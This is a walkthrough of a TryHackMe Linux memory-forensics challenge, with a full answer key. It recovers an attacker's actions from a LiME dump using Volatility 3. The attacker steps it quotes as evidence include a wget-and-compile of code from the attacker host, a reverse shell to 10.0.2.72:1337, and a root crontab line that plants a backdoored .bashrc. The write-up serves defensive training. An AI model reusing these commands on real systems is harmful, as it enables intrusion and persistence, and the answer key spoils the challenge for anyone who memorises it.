# TryHackMe | Profiles (`profilesroom`)

- **URL**: https://tryhackme.com/room/profilesroom
- **Difficulty**: Medium | **Tier**: Free | **Type**: Challenge
- **Category**: Digital Forensics / Memory Forensics (Linux, Blue Team)
- **Scenario**: A Linux database server showed suspicious activity. The server has been taken offline, and only a LiME memory dump (`linux.mem`, 4 GB, Ubuntu 20.04, kernel 5.4.0-166-generic) is provided. The room's tagline "No profile? No problem" is the hint: no Volatility profile is shipped, so you must make the memory image analyzable yourself.

## Summary of Answers

| # | Question | Answer |
|---|----------|--------|
| Q1 | What is the exposed root password? | `Ftrccw45PHyq` |
| Q2 | What time was the users.db file approximately accessed? | `2023-11-07 03:49:45` |
| Q3 | What is the MD5 hash of the malicious file found? | `0511ccaad402d6d13ce801e1e9136ba2` |
| Q4 | IP address and port of the malicious actor? | `10.0.2.72:1337` |
| Q5 | Full path of the cronjob file and its inode number? | `/var/spool/cron/crontabs/root:131127` |
| Q6 | What command is found inside the cronjob file? | `cp /opt/.bashrc /root/.bashrc` |

## Walkthrough

### 1. Building a symbol file ("No profile? No problem")

The dump banner identifies the kernel exactly:

```
vol -f linux.mem banners.Banners
Linux version 5.4.0-166-generic (buildd@lcy02-amd64-011) (gcc 9.4.0 ...)
#183-Ubuntu SMP Mon Oct 2 11:28:33 UTC 2023 (Ubuntu 5.4.0-166.183-generic 5.4.252)
```

Since no ISF/profile ships with the room, build one for Ubuntu 5.4.0-166-generic (x64):

1. Download the matching kernel debug ddeb from Ubuntu's ddeb archive:
   `http://ddebs.ubuntu.com/ubuntu/pool/main/l/linux/linux-image-unsigned-5.4.0-166-generic-dbgsym_5.4.0-166.183_amd64.ddeb`
2. Extract it: `dpkg-deb -x ... extracted` → `extracted/usr/lib/debug/boot/vmlinux-5.4.0-166-generic`
3. Build the ISF: `dwarf2json linux --elf vmlinux-5.4.0-166-generic > Ubuntu-5.4.0-166-generic-x64.json`
4. Install into `~/.cache/volatility3/symbols/` (or pass `-s`).

With that in place, all Linux plugins work (`linux.pslist` validates the kernel layer). The same idea works for Volatility 2 (dwarfdump + System.map → module.dwarf profile), which is what the room recommends; Volatility 3 is used here because it is what is available on this analyst box.

### 2. Attacker activity from bash history (`linux.bash`)

```
vol -f linux.mem linux.bash
1076  bash  2023-11-07 03:49:45  su rootFtrccw45PHyq
1076  bash  2023-11-07 03:49:45  sqlite3 users.db
1076  bash  2023-11-07 03:50:11  wget 10.0.2.72/shell.c && gcc shell.c -o pkexecc && rm shell.c
1076  bash  2023-11-07 03:50:17  ./pkexecc
```

- **Q1 (root password)**: The attacker typed the root password straight after `su root`, so it leaked into history: `Ftrccw45PHyq`. Verified independently against the in-memory shadow hash carved from the dump:
  `$6$sDVMWUpyo2T8WC1b$zbxbe...` — `openssl passwd -6 -salt sDVMWUpyo2T8WC1b Ftrccw45PHyq` reproduces the exact hash.
- **Q2 (users.db access time)**: The `sqlite3 users.db` history entry is timestamped `2023-11-07 03:49:45` — the same second the SSH session for `paco` was accepted (`sshd[1002]: Accepted password for paco from 10.0.2.72 port 53888`). The page-cache inode for `/home/paco/users.db` still carries an older on-disk atime (03:42:22) because the filesystem is mounted `relatime`, so the memory-derived history timestamp is the correct answer: `2023-11-07 03:49:45`.

### 3. The reverse shell and the attacker's address (`linux.sockstat`)

```
sh  1093  10.0.2.73:41012 -> 10.0.2.72:1337  ESTABLISHED
su  1095  bash 1097  (same socket inherited)
sshd[1002]  10.0.2.73:22 <- 10.0.2.72:53888
```

- **Q4**: The malicious binary spawned `/bin/sh` connected back to the attacker at **10.0.2.72:1337** (confirmed by kernel log: `process 'pkexecc' launched '/bin/sh' with NULL argv`).

### 4. Recovering the malicious file and its MD5 (`linux.pagecache`)

`linux.pagecache.Files` walks in-memory inodes and shows:

```
InodeNum  FilePath                        InodeSize
655377    /home/paco/pkexecc              16968   (-rwxrwxr-x, modified 03:50:11)
655374    /home/paco/users.db              8192
131127    /var/spool/cron/crontabs/root    40
```

Recover the file's cached pages:

```
vol -f linux.mem -o dump_out linux.pagecache.InodePages --find /home/paco/pkexecc --dump
# -> inode_0x8903b2364120.dmp (16968 bytes, complete ELF, contains "10.0.2.72", "/bin/sh", "socket")
md5sum dump_out/inode_0x8903b2364120.dmp
0511ccaad402d6d13ce801e1e9136ba2
```

- **Q3**: `0511ccaad402d6d13ce801e1e9136ba2`

### 5. Persistence: the malicious cronjob (`linux.pagecache`)

The attacker also established persistence:

```
echo '* * * * * cp /opt/.bashrc /root/.bashrc' >> /var/spool/cron/crontabs/root
```

Cron complained in the logs: `cron[653]: (root) INSECURE MODE (mode 0600 expected) (crontabs/root)`.

- **Q5**: The cronjob file is `/var/spool/cron/crontabs/root` with inode `131127` → `/var/spool/cron/crontabs/root:131127`
- **Q6**: Recovering that inode's 40 cached bytes yields exactly one line:
  `* * * * * cp /opt/.bashrc /root/.bashrc` → the command is `cp /opt/.bashrc /root/.bashrc` (a backdoored `.bashrc` copied over root's every minute).

## Attack timeline (all UTC)

| Time | Event |
|------|-------|
| 03:49:05 | Server (re)boots after attacker-issued `reboot` |
| 03:49:45 | SSH login as `paco` from 10.0.2.72; attacker runs `su root` (password exposed in history) and `sqlite3 users.db` |
| 03:50:11 | Downloads `shell.c` from attacker host, compiles to `pkexecc` |
| 03:50:17 | Runs `pkexecc` → reverse shell to 10.0.2.72:1337, becomes root via `su` |
| 03:51:30 | Writes `* * * * * cp /opt/.bashrc /root/.bashrc` into `/var/spool/cron/crontabs/root` |
| 03:51:49 | Direct SSH login as root from 10.0.2.72 |
| 03:52:37 | Attacker loads LiME and takes the memory dump we are analyzing |

## Lessons / pitfalls

- A Linux memory dump without a profile is fully analyzable if you can identify the exact kernel build from `banners.Banners` and rebuild a symbol table from the distro's debug packages (ddeb + dwarf2json for vol3, dwarfdump + System.map for vol2).
- `linux.pagecache.Files` / `InodePages --dump` are the Linux equivalents of file carving: they give inode numbers and can recover full file contents straight from the page cache — no disk image needed.
- Bash history concatenated a typed password onto the `su root` command line, exposing the root credential; always cross-check carved candidates against in-memory `/etc/shadow` hashes.
- `relatime` means a recent file access may not update atime — prefer bash-history/audit timestamps over inode atime for "when was it accessed" questions.
